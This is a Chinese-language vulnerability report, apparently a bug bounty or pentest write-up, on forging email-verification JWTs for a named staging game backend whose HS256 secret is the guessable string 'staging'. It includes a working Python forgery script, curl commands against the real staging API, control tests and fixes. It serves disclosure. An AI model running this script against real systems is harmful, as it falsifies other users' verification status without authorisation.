# staging 玩家后端 verify-email 令牌离线伪造（HS256 密钥 "staging"，playerId 跨玩家回写）

## 原理
`POST /player/account/register/verify-email` 接收 `{"token": "..."}`，把 token 当作 HS256 JWT 验签，签名密钥为硬编码固定串 `staging`（与会话 JWT 同一弱密钥来源）。验签通过后 handler 直接按 payload 里的 `playerId` 查库并写回 `emailVerified=true`：

- **不要求 Authorization**（接口本身未鉴权）；
- **不校验 token 与请求者/邮箱的绑定**——token 里写谁的 playerId 就改谁的状态；
- token 校验为一次性（重放 400）、有 exp（过期 400）。

所以只要拿到目标玩家 UUID，就能离线伪造令牌，把任意玩家的 `isUserVerified` 由 false 翻成 true，无需访问受害者邮箱。

## 前置条件
- 能访问 staging API 基址，请求必须带 `Site-Domain: player-portal.staging.rubyscion.tech`。
- 目标玩家的 `playerId`（UUID）。来源：自己会话 JWT 的 `userUUID`（只作结构模板）、历史归档邮件链接、前端数据/公开面。
- 无需登录态、无需受害者邮箱、无需验证码。

## 复现步骤

### 0) 自建玩家拿基线（可选，用于对照）
注册/登录一个自建玩家 B，取到 B 的 sessionToken 与 B 的 playerId。

```bash
curl -s 'https://api.staging.rubyscion.tech/player/authentication/verified' \
  -H 'Site-Domain: player-portal.staging.rubyscion.tech' \
  -H 'Authorization: Bearer <B_session>'
# 200 {"isUserVerified":false}
```

### 1) 离线签发 + 未鉴权提交

```python
#!/usr/bin/env python3
import base64, hmac, hashlib, json, time, sys, requests

API    = "https://api.staging.rubyscion.tech"
SITE   = "player-portal.staging.rubyscion.tech"
SECRET = b"staging"

def b64u(b: bytes) -> bytes:
    return base64.urlsafe_b64encode(b).rstrip(b"=")

def forge(player_id: str, email: str, ttl: int = 86400, secret: bytes = SECRET) -> str:
    header  = {"alg": "HS256", "typ": "JWT"}
    now     = int(time.time())
    payload = {"playerId": player_id, "email": email, "iat": now, "exp": now + ttl}
    signing = b".".join([
        b64u(json.dumps(header,  separators=(",", ":")).encode()),
        b64u(json.dumps(payload, separators=(",", ":")).encode()),
    ])
    sig = b64u(hmac.new(secret, signing, hashlib.sha256).digest())
    return (signing + b"." + sig).decode()

def submit(token: str):
    return requests.post(
        f"{API}/player/account/register/verify-email",
        headers={"Site-Domain": SITE, "Content-Type": "application/json"},
        json={"token": token}, timeout=20,
    )

def verified(session: str):
    return requests.get(
        f"{API}/player/authentication/verified",
        headers={"Site-Domain": SITE, "Authorization": f"Bearer {session}"},
        timeout=20,
    ).json()

if __name__ == "__main__":
    target_uuid  = sys.argv[1]                 # 目标玩家 playerId
    target_email = sys.argv[2] if len(sys.argv) > 2 else "x@example.com"
    r = submit(forge(target_uuid, target_email))
    print(r.status_code, r.text)
    # 期望 201 {"emailVerified":true}
```

```bash
python3 verify_email_forge.py <target_player_uuid> <target_email>
```

### 2) 验证状态被翻转

```bash
curl -s 'https://api.staging.rubyscion.tech/player/authentication/verified' \
  -H 'Site-Domain: player-portal.staging.rubyscion.tech' \
  -H 'Authorization: Bearer <target_player_session>'
# 200 {"isUserVerified":true}   （此前为 false）
```

### 3) 证伪对照（必做）

| 组 | token 构造 | 期望响应 |
|---|---|---|
| A | HS256(payload playerId=目标, secret=`staging`) | **201 {"emailVerified":true}** |
| B | 同 payload，secret=`wrongsecret` 或 `default` | 400 {"message":"That token was not valid","code":"INVALID_TOKEN"} |
| C | 身份 claim 用 `userUUID`/`sub`/`id`/`userId`/`uid` 代替 `playerId` | 500 `Cannot read properties of null (reading 'email')`（handler 只认 playerId 查库） |
| D | 同一 token 重放 / exp 已过期 | 400 INVALID_TOKEN |

B/C/D 成立才说明 A 的 201 确实来自密钥正确的伪造令牌，而不是任意输入被吞。

### 4) 生产对照
同一伪造令牌打 `https://api.production.rubyscion.tech/player/account/register/verify-email` → 400 INVALID_TOKEN，生产玩家 `isUserVerified` 保持 false。**影响边界为 staging**（生产 verify-email 签名密钥不是 "staging"）。

## 影响
- 绕过邮箱验证门禁，把任意玩家标成"已验真"（身份状态伪造）。
- 未连带 KYC：`/player/kyc/redemption/check` 仍 401（sumsub challenge 不受影响）。
- 一次性 token + 需要目标 playerId，故不是会话接管；会话接管见同源弱密钥条目（session/open，userUUID claim）。

## 失败时常见原因
- **400 INVALID_TOKEN**：密钥不对（生产/"default"/wrongsecret）、token 已被用过（一次性）、exp 已过期、header alg 不是 HS256。先跑上面的 B 对照确认密钥。
- **500 Cannot read properties of null (reading 'email')**：payload 身份 claim 名不是 `playerId`，或该 playerId 在 staging 库里不存在。
- **201 但 verified 没变**：检查查的是不是同一环境（staging 与 production 数据库隔离），以及查询时用的是不是目标玩家本人的会话。
- **403/网关拦截**：漏了 `Site-Domain: player-portal.staging.rubyscion.tech`，或走生产基址（生产密钥不同，必然 400）。
- 每次重试都要重新签发 token，不要把"重放 400"误判为密钥错误。

## 修复建议
verify-email 签名密钥不要用环境名/产品名等可猜字符串，且 staging 与生产使用独立随机密钥；token 必须绑定签发对象（一次性 nonce 存库 + 与 playerId/邮箱绑定校验），并在接口层要求调用者认证。
